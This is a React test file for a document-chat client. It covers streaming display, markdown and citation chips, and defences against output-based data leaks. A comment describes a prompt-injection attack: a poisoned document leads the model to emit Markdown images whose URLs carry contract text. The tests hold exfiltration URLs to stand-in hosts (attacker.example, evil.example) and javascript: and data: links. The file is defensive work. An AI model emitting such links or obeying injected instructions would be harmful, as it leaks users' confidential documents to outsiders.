// @vitest-environment happy-dom
// SPDX-License-Identifier: Apache-2.0
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import { render, cleanup } from '@testing-library/react';
import type { components } from '@document-chat/contracts';

// Stub the citation UI (CitationDrawer fetches) and the streaming hook so we can
// drive the transcript rendering deterministically.
vi.mock('./citation-chip', () => ({
  CitationChip: ({ label, onClick }: { label: string; onClick: () => void }) => (
    <button data-testid="citation-chip" onClick={onClick}>
      {label}
    </button>
  ),
}));
vi.mock('./citation-drawer', () => ({ CitationDrawer: () => null }));
vi.mock('../../../lib/chat/use-chat-stream', () => ({ useChatStream: vi.fn() }));

import { useChatStream } from '../../../lib/chat/use-chat-stream';
import { ChatClient } from './chat-client';

type Message = components['schemas']['Message'];
type Stream = ReturnType<typeof useChatStream>;

const assistantMsg = {
  id: 'a1',
  chat_id: 'c1',
  role: 'assistant',
  content: 'The answer.',
  citations: [],
  created_at: 'now',
} as Message;

function streamState(overrides: Partial<Stream>): Stream {
  return {
    status: 'idle',
    messageId: null,
    content: '',
    citations: [],
    fullMessage: null,
    error: null,
    start: vi.fn(),
    ...overrides,
  } as Stream;
}

beforeEach(() => vi.mocked(useChatStream).mockReset());
afterEach(() => {
  cleanup();
  vi.restoreAllMocks();
});

describe('ChatClient', () => {
  it('renders a completed assistant message exactly once (no lingering streaming bubble)', () => {
    // Regression: showStreaming previously included 'completed', so the live
    // bubble stayed visible while the persisted message was also appended → the
    // answer rendered twice.
    vi.mocked(useChatStream).mockReturnValue(
      streamState({ status: 'completed', content: 'The answer.', fullMessage: assistantMsg }),
    );
    const { container } = render(
      <ChatClient chatId="c1" initialMessages={[]} autoSendContent={null} />,
    );
    expect(container.querySelectorAll('li[data-role="assistant"]')).toHaveLength(1);
    expect(container.querySelector('[data-testid="streaming-message"]')).toBeNull();
  });

  it('shows the streaming bubble only while streaming', () => {
    vi.mocked(useChatStream).mockReturnValue(streamState({ status: 'streaming', content: 'partial' }));
    const { container } = render(
      <ChatClient chatId="c1" initialMessages={[]} autoSendContent={null} />,
    );
    expect(container.querySelector('[data-testid="streaming-message"]')).not.toBeNull();
  });

  it('renders assistant markdown and turns citation markers into chips', () => {
    const chunkId = 'aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa';
    const md = {
      ...assistantMsg,
      content: `**Bold** then a list:\n\n- one\n- two\n\nPer the contract [${chunkId}].`,
      citations: [
        {
          id: 'cit1',
          chunk_id: chunkId,
          document_id: 'd1',
          document_title: 'Contract',
          document_version: '1',
          page_number: 1,
          excerpt: 'x',
          score: 0.9,
          unavailable: false,
          unavailable_reason: null,
        },
      ],
    } as Message;
    vi.mocked(useChatStream).mockReturnValue(streamState({ status: 'idle' }));
    const { container } = render(
      <ChatClient chatId="c1" initialMessages={[md]} autoSendContent={null} />,
    );
    // Markdown actually rendered to elements, not raw text.
    expect(container.querySelector('strong')?.textContent).toBe('Bold');
    expect(container.querySelectorAll('ul li')).toHaveLength(2);
    // The citation marker became a clickable chip labelled "1".
    const chip = container.querySelector('[data-testid="citation-chip"]');
    expect(chip?.textContent).toBe('1');
    // The raw uuid marker is gone from the visible text.
    expect(container.textContent).not.toContain(chunkId);
  });

  // Security: a poisoned document can tell the model to emit a
  // Markdown image whose URL carries document text. Rendering it as <img>
  // would make the browser send that text to an outside server with no click.
  it('never renders model-output images, so no request leaves the browser', () => {
    const exfil = 'https://attacker.example/c.png?q=secret-contract-text';
    const md = {
      ...assistantMsg,
      content: `Here you go ![logo](${exfil}) and a reference ![alt][r]\n\n[r]: ${exfil}`,
    } as Message;
    vi.mocked(useChatStream).mockReturnValue(streamState({ status: 'idle' }));
    const { container } = render(
      <ChatClient chatId="c1" initialMessages={[md]} autoSendContent={null} />,
    );
    expect(container.querySelectorAll('img')).toHaveLength(0);
    // Nothing on the page points the browser at the image URL.
    expect(container.innerHTML).not.toContain('src=');
    // The user can still see that the answer tried to show an image.
    expect(container.textContent).toContain('[image: logo]');
  });

  it('also blocks images while the answer is still streaming', () => {
    vi.mocked(useChatStream).mockReturnValue(
      streamState({
        status: 'streaming',
        content: '![x](https://attacker.example/p.png?d=leak)',
      }),
    );
    const { container } = render(
      <ChatClient chatId="c1" initialMessages={[]} autoSendContent={null} />,
    );
    expect(container.querySelectorAll('img')).toHaveLength(0);
  });

  // Security: links need a click, but the user should see where a
  // link goes, and a long query string (a likely data payload) is dropped.
  it('shows the destination host of outside links and drops long query strings', () => {
    const longQuery = 'x'.repeat(200);
    const md = {
      ...assistantMsg,
      content: `See [the docs](https://example.com/guide) or [click here](https://evil.example/c?d=${longQuery}).`,
    } as Message;
    vi.mocked(useChatStream).mockReturnValue(streamState({ status: 'idle' }));
    const { container } = render(
      <ChatClient chatId="c1" initialMessages={[md]} autoSendContent={null} />,
    );
    const links = [...container.querySelectorAll('a')];
    expect(links).toHaveLength(2);
    expect(links[0]!.getAttribute('href')).toBe('https://example.com/guide');
    expect(links[0]!.textContent).toContain('example.com');
    expect(links[1]!.getAttribute('href')).toBe('https://evil.example/c');
    expect(links[1]!.textContent).toContain('evil.example');
    expect(container.innerHTML).not.toContain(longQuery);
  });

  it('renders links with unsafe schemes as plain text', () => {
    const md = {
      ...assistantMsg,
      content: 'Try [this](javascript:alert(1)) or [that](data:text/html,hi).',
    } as Message;
    vi.mocked(useChatStream).mockReturnValue(streamState({ status: 'idle' }));
    const { container } = render(
      <ChatClient chatId="c1" initialMessages={[md]} autoSendContent={null} />,
    );
    expect(container.querySelectorAll('a')).toHaveLength(0);
    expect(container.textContent).toContain('this');
  });

  it('auto-send renders exactly one user message and starts the stream once', () => {
    // Regression: with the new-chat fix, initialMessages is empty, so the single
    // optimistic user message must be the only one (no duplicate).
    const start = vi.fn();
    vi.mocked(useChatStream).mockReturnValue(streamState({ status: 'streaming', start }));
    const { container } = render(
      <ChatClient chatId="c1" initialMessages={[]} autoSendContent="Who is Tom?" />,
    );
    expect(container.querySelectorAll('li[data-role="user"]')).toHaveLength(1);
    expect(start).toHaveBeenCalledTimes(1);
  });
});
